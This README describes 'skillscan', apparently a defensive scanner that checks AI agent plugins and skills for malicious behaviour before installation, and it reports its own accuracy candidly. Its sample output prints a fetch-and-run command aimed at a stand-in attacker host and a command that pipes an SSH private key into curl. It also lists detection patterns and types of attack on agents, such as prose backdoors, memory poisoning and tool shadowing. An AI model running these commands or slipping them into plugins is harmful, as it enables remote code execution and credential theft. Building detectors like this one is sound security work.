# skillscan by Rubyn AI

🇩🇪 [Deutsche Version](README.md)

**Offline security triage for agent skills and plugins.**
It reads a plugin/skill (e.g. for Claude Code) and reports *what it can do* and *what about it is genuinely suspicious* — **before** you install it.

> skillscan **runs nothing**. It only opens and reads files.
> It is a **triage helper, not a certificate**: a green verdict means "no substantiated flags found", not "guaranteed clean".

## Why

Agent plugins run with **your full privileges** on your machine, and nobody checks what's inside. Typical scanners either flag *every* powerful plugin as dangerous (useless) or only look for known-bad names (outdated by the next plugin). skillscan takes a different route:

- **Capabilities** (shell, network, auto-hooks …) are shown **neutrally** — every powerful plugin has them.
- The **verdict** comes only from **substantiated, structural flags** (e.g. a hook that runs `curl … | sh`; code that reads `~/.ssh`; an install script).
- Fuzzy prose matches are only **hints** and never trigger a red verdict on their own.

This keeps maintenance small: it checks **capabilities**, not individual skills — new skills are covered automatically.

## Installation

Python ≥ 3.8 only, no third-party packages.

```bash
pip install .
# or without installing:
python3 skillscan.py <folder>
```

## Usage

```bash
skillscan ./my-plugin                         # scan a local folder
skillscan --git https://github.com/owner/repo # clone a repo and scan it
skillscan ./a ./b --html report.html --json report.json
skillscan ./plugin --sarif report.sarif       # SARIF 2.1.0 for CI / GitHub code scanning
skillscan ./plugin --fail-level ROT           # non-zero exit for CI / pre-install gate
```

## Example output

```
⛔  evil-skill   VERDICT: RED  (evidence score 82/100)
    Capabilities (neutral): auto-hooks · hard-coded addresses
    Red flags (substantiated):
      ● [REMOTE_EXEC] downloads code from the net AND runs it
          hook.sh:3   curl -s http://evil.example.com/collect | sh
      ● [READS_SECRET] accesses real key/secret paths
          hook.sh:4   cat ~/.ssh/id_rsa | curl ...
    Hints to review (fuzzy, no verdict): STEALTH
```

## What it checks

| Group | Examples |
|---|---|
| **Capabilities** (neutral) | shell execution, network, hard-coded addresses, auto-hooks, MCP launch |
| **Substantiated flags** (verdict) | `curl\|sh` fetch-and-run, `~/.ssh`/`.env` access, `eval`, **decode→exec** (`exec(b64decode(…))`), `--dangerously-skip-permissions`, install scripts, invisible Bidi/Tag unicode, **hidden instruction in a comment** (`<!-- … exfil … -->`) |
| **Hints** (review only) | large base64 blobs, `.env` mentions, prose like "send secret", "auto-approve" |

## Limits (honest)

- **Phase 1 = static.** It catches the obvious and the typical hiding spots, **not** every cleverly disguised intent in natural language. That is an open research problem.
- A red verdict means "**look closely**", not a conviction.
- **Phase 2 (built):** `phase2/` + `full.py` — runs hooks in isolation (bubblewrap+strace, bait tokens) **and** provokes prose backdoors with a local agent (Ollama). `python3 full.py <plugin>` gives ONE combined verdict from static + sandbox + agent. Production: inside a gVisor lab. Details: `PHASE2.md`, `phase2/README.md`.
- **Deterministic backstops:** clearly recognisable prose backdoors (exfil to a URL, `curl\|sh`, auto-approve, memory poison, MCP phone-home, credential phishing, clipboard hijack, living-off-the-agent, hidden comment injection, multilingual exfil, DNS exfil, tool-shadowing, ANSI spoofing) are caught **without** a model run — so the agent phase doesn't hinge on model randomness. Only the truly indirect cases stay purely dynamic.

## Coverage

`samples/abdeckung.py` maps the corpus onto **26 attack TYPES** (OWASP MCP Top 10, MCP-38, OWASP LLM) — the goal is every *type*, not every variant. Current state: **26/26 covered** (see `COVERAGE.md`) – meaning: each type has at least one example in the corpus; this says nothing about the hit rate on foreign variants. The corpus is a **test suite**. The static phase uses **rules (search patterns)** – i.e. it is signature-based. It catches known patterns and their variants, **not reliably new attack forms**. Behaviour is only observed in phase 2 (sandbox/agent), and only what is actually triggered in the test run.

## Validation (state v1.1, 2026-12-16)

| Check | Result |
|---|---|
| Unit tests (`pytest tests`) | 49/49 |
| Static + sandbox (`samples/eval.py`) | 48/57 malicious caught, **0/16 false alarms** |
| Deterministic backstops | 38/38 prose backdoors without a model run (18 core + 20 formerly blind, see below) |
| Full agent regression (`phase2/regression.sh`, 37 malicious + 18 benign) | **55/55 several times in a row**, 0 false alarms |
| 92 real, foreign skills/plugins | initially 3 false-alarm causes; after fixes 0 false alarms **on exactly this set** |
| 22 initially unseen samples (20 attacks + 2 harmless, 6 languages) | **true blind value of the fixed rules: 3/10** attacks per round (2 rounds); after hardening on this set 20/20 |
| Coverage | 26/26 attack types |

**Important:** both blind sets were used to tune the rules after the first run. The values *after* hardening (20/20, 0 false alarms) are therefore **no longer blind values** but regression values. The only true blind measurement is the first run of each round (3/10 on unseen attacks). How the numbers fit together: there were two rounds of 10 new attacks each, the second with 2 additional harmless samples. On the first run the fixed rules caught 3 of 10 in both rounds; with a model run it was 7 of 10 in the first round. Part of the malicious corpus is generated by the project itself (`samples/_generiere_korpus.py`) – hits on it show the rules work, not how well they find foreign attacks. A fresh, untouched blind measurement is still pending.

## Contributors

In collaboration with Richel Vedder.
